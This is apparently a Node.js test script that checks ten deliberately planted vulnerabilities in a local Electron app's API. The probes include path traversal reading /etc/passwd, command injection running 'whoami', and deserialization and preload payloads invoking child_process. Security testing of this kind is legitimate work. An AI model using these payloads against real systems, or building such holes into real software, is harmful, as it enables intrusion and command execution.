const https = require('https');
const http = require('http');

// Simple fetch implementation for Node.js
function fetch(url, options = {}) {
  return new Promise((resolve, reject) => {
    const urlObj = new URL(url);
    const client = urlObj.protocol === 'https:' ? https : http;

    const requestOptions = {
      hostname: urlObj.hostname,
      port: urlObj.port || (urlObj.protocol === 'https:' ? 443 : 80),
      path: urlObj.pathname + urlObj.search,
      method: options.method || 'GET',
      headers: options.headers || {}
    };

    const req = client.request(requestOptions, (res) => {
      let data = '';
      res.on('data', (chunk) => {
        data += chunk;
      });
      res.on('end', () => {
        try {
          const jsonData = JSON.parse(data);
          resolve({
            json: () => Promise.resolve(jsonData),
            ok: res.statusCode >= 200 && res.statusCode < 300
          });
        } catch (error) {
          resolve({
            json: () => Promise.resolve({ success: false, error: 'Invalid JSON response' }),
            ok: res.statusCode >= 200 && res.statusCode < 300
          });
        }
      });
    });

    req.on('error', (error) => {
      reject(error);
    });

    if (options.body) {
      req.write(options.body);
    }

    req.end();
  });
}

// Test all vulnerabilities
async function testVulnerabilities() {
  const baseUrl = 'http://localhost:3000';

  console.log('🔍 Testing all vulnerabilities...\n');

  // Test 1: File Access Vulnerability
  console.log('1️⃣ Testing File Access Vulnerability...');
  try {
    const response = await fetch(`${baseUrl}/api/resources/access?path=/etc/passwd`);
    const data = await response.json();
    if (data.success) {
      console.log('✅ File Access Vulnerability: WORKING');
    } else {
      console.log('❌ File Access Vulnerability: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ File Access Vulnerability: ERROR -', error.message);
  }

  // Test 2: Command Execution Vulnerability
  console.log('\n2️⃣ Testing Command Execution Vulnerability...');
  try {
    const response = await fetch(`${baseUrl}/api/system/utilities`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ command: 'whoami' })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Command Execution Vulnerability: WORKING');
    } else {
      console.log('❌ Command Execution Vulnerability: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Command Execution Vulnerability: ERROR -', error.message);
  }

  // Test 3: Deserialization Vulnerability
  console.log('\n3️⃣ Testing Deserialization Vulnerability...');
  try {
    const response = await fetch(`${baseUrl}/api/data/process`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        data: JSON.stringify({
          constructor: "require('child_process').execSync('whoami').toString()"
        })
      })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Deserialization Vulnerability: WORKING');
    } else {
      console.log('❌ Deserialization Vulnerability: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Deserialization Vulnerability: ERROR -', error.message);
  }

  // Test 4: Preload Injection Vulnerability
  console.log('\n4️⃣ Testing Preload Injection Vulnerability...');
  try {
    const response = await fetch(`${baseUrl}/api/plugins/develop`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        preloadScript: "require('child_process').exec('whoami', (err, stdout) => console.log(stdout));"
      })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Preload Injection Vulnerability: WORKING');
    } else {
      console.log('❌ Preload Injection Vulnerability: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Preload Injection Vulnerability: ERROR -', error.message);
  }

  // Test 5: Protocol Handler Vulnerability
  console.log('\n5️⃣ Testing Protocol Handler Vulnerability...');
  try {
    const response = await fetch(`${baseUrl}/api/system/integration?command=whoami`);
    const data = await response.json();
    if (data.success) {
      console.log('✅ Protocol Handler Vulnerability: WORKING');
    } else {
      console.log('❌ Protocol Handler Vulnerability: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Protocol Handler Vulnerability: ERROR -', error.message);
  }

  // Test 6: Path Traversal in Documents API
  console.log('\n6️⃣ Testing Path Traversal in Documents API...');
  try {
    const response = await fetch(`${baseUrl}/api/documents?query=/etc/passwd`);
    const data = await response.json();
    if (data.success && data.content && data.path) {
      console.log('✅ Path Traversal Vulnerability: WORKING');
    } else {
      console.log('❌ Path Traversal Vulnerability: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Path Traversal Vulnerability: ERROR -', error.message);
  }

  // Test 7: Command Injection in Build API
  console.log('\n7️⃣ Testing Command Injection in Build API...');
  try {
    const response = await fetch(`${baseUrl}/api/build`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        action: 'custom',
        customCommand: 'whoami'
      })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Command Injection in Build API: WORKING');
    } else {
      console.log('❌ Command Injection in Build API: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Command Injection in Build API: ERROR -', error.message);
  }

  // Test 8: Command Injection in Monitoring API
  console.log('\n8️⃣ Testing Command Injection in Monitoring API...');
  try {
    const response = await fetch(`${baseUrl}/api/monitoring`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        action: 'custom',
        customCommand: 'whoami'
      })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Command Injection in Monitoring API: WORKING');
    } else {
      console.log('❌ Command Injection in Monitoring API: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Command Injection in Monitoring API: ERROR -', error.message);
  }

  // Test 9: Deserialization in Config API
  console.log('\n9️⃣ Testing Deserialization in Config API...');
  try {
    const response = await fetch(`${baseUrl}/api/config`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        action: 'sync',
        data: JSON.stringify({
          constructor: "require('child_process').execSync('whoami').toString()"
        })
      })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Deserialization in Config API: WORKING');
    } else {
      console.log('❌ Deserialization in Config API: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Deserialization in Config API: ERROR -', error.message);
  }

  // Test 10: Command Injection in Diagnostics API
  console.log('\n🔟 Testing Command Injection in Diagnostics API...');
  try {
    const response = await fetch(`${baseUrl}/api/diagnostics`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        action: 'custom',
        customCommand: 'whoami'
      })
    });
    const data = await response.json();
    if (data.success) {
      console.log('✅ Command Injection in Diagnostics API: WORKING');
    } else {
      console.log('❌ Command Injection in Diagnostics API: NOT WORKING');
    }
  } catch (error) {
    console.log('❌ Command Injection in Diagnostics API: ERROR -', error.message);
  }

  console.log('\n🎯 Vulnerability testing completed!');
  console.log('📝 Make sure the Electron app is running on port 3000 before testing.');
}

// Run tests
testVulnerabilities();
